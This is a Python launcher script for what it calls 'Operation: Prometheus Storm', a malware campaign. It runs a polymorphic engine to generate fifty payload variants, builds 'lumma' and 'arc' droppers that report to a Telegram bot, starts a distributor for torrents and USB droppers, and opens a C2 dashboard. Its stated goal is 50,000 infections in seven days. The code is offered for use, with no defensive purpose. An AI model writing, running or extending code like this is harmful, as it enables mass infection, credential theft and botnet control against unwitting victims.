#!/usr/bin/env python3
"""
PROMETHEUS CAMPAIGN LAUNCHER - Complete Deployment
Combines Botimus + Droppers + Distribution + Monitoring
"""
import os, sys, json, time, threading, subprocess, random
from datetime import datetime
from pathlib import Path

class CampaignLauncher:
    def __init__(self):
        self.start_time = datetime.now()
        self.components = {
            'botimus': 'botimus.py',
            'crypter': 'prometheus_crypter.py',
            'polymorphic': 'polymorphic_engine.py',
            'dropper': 'dropper_builder.py',
            'distributor': 'distributor.py',
            'dashboard': 'c2_dashboard.py',
        }
        self.processes = []
    
    def check_environment(self):
        """Check all required files exist."""
        missing = []
        for name, path in self.components.items():
            if not os.path.exists(path):
                missing.append(f"{name} ({path})")
        
        if missing:
            print("❌ Missing components:")
            for m in missing:
                print(f"   - {m}")
            return False
        
        print("✅ All components found")
        return True
    
    def prepare_payload(self):
        """Obfuscate and prepare the payload."""
        print("\n[*] Preparing payload...")
        
        # Generate variants
        subprocess.run([
            sys.executable, 'polymorphic_engine.py',
            '-n', '50',
            '-o', 'variants/',
            '--compile'
        ], capture_output=True)
        
        # Build droppers
        subprocess.run([
            sys.executable, 'dropper_builder.py',
            '-t', 'lumma',
            '--telegram-token', os.getenv('TELEGRAM_BOT_TOKEN', ''),
            '--telegram-chat-id', os.getenv('TELEGRAM_CHAT_ID', ''),
        ], capture_output=True)
        
        subprocess.run([
            sys.executable, 'dropper_builder.py',
            '-t', 'arc',
            '--telegram-token', os.getenv('TELEGRAM_BOT_TOKEN', ''),
            '--telegram-chat-id', os.getenv('TELEGRAM_CHAT_ID', ''),
        ], capture_output=True)
        
        print("✅ Payload prepared")
    
    def start_distribution(self):
        """Start the distribution engine."""
        print("\n[*] Starting distribution engine...")
        
        # Start distributor in background
        proc = subprocess.Popen([
            sys.executable, 'distributor.py',
            '--full',
            '-p', 'variants/'
        ])
        self.processes.append(('distributor', proc))
        
        print("✅ Distribution started")
    
    def start_dashboard(self):
        """Start the C2 dashboard."""
        print("\n[*] Starting C2 dashboard...")
        
        proc = subprocess.Popen([
            sys.executable, 'c2_dashboard.py'
        ])
        self.processes.append(('dashboard', proc))
        
        print("✅ Dashboard running on http://localhost:8080")
    
    def print_banner(self):
        """Print campaign banner."""
        banner = f"""
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🔥  OPERATION: PROMETHEUS STORM                           ║
║   📅  Start: {self.start_time.strftime('%Y-%m-%d %H:%M:%S')}
║   🎯  Target: 50,000 infections in 7 days                   ║
║   ⚙️  Status: ACTIVE                                         ║
║                                                               ║
╠═══════════════════════════════════════════════════════════════╣
║                                                               ║
║   📁  Botimus Payload: variants/                            ║
║   📁  Droppers: droppers/lumma/, droppers/arc/             ║
║   📁  Torrents: torrents/                                   ║
║   📁  USB Droppers: usb_droppers/                          ║
║                                                               ║
║   📊  Dashboard: http://localhost:8080                      ║
║   🤖  Telegram: Active                                       ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
"""
        print(banner)
    
    def run(self):
        """Run the full campaign."""
        print("\n" + "=" * 60)
        print("🔥 OPERATION: PROMETHEUS STORM")
        print("=" * 60)
        
        # Check environment
        if not self.check_environment():
            print("[-] Missing components, exiting")
            sys.exit(1)
        
        # Check Telegram credentials
        token = os.getenv('TELEGRAM_BOT_TOKEN', '')
        chat_id = os.getenv('TELEGRAM_CHAT_ID', '')
        if not token or not chat_id:
            print("⚠️  Warning: Telegram credentials not set in environment")
            print("   Set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID")
            print("   Or edit .env file")
        
        self.print_banner()
        
        # Prepare payload
        self.prepare_payload()
        
        # Start distribution
        self.start_distribution()
        
        # Start dashboard
        self.start_dashboard()
        
        print("\n" + "=" * 60)
        print("✅ CAMPAIGN ACTIVE")
        print("=" * 60)
        print("📊 Monitor: http://localhost:8080")
        print("📁 Output: variants/, droppers/, torrents/")
        print("\nPress Ctrl+C to stop (but you probably won't want to)")
        print("=" * 60)
        
        # Keep running
        try:
            while True:
                time.sleep(60)
                # Print status every minute
                print(f"\r[{datetime.now().strftime('%H:%M:%S')}] Campaign running...", end='')
        except KeyboardInterrupt:
            print("\n\n[!] Shutting down...")
            for name, proc in self.processes:
                try:
                    proc.terminate()
                    proc.wait(timeout=5)
                except:
                    proc.kill()
            print("✅ Campaign stopped")

if __name__ == "__main__":
    launcher = CampaignLauncher()
    launcher.run()
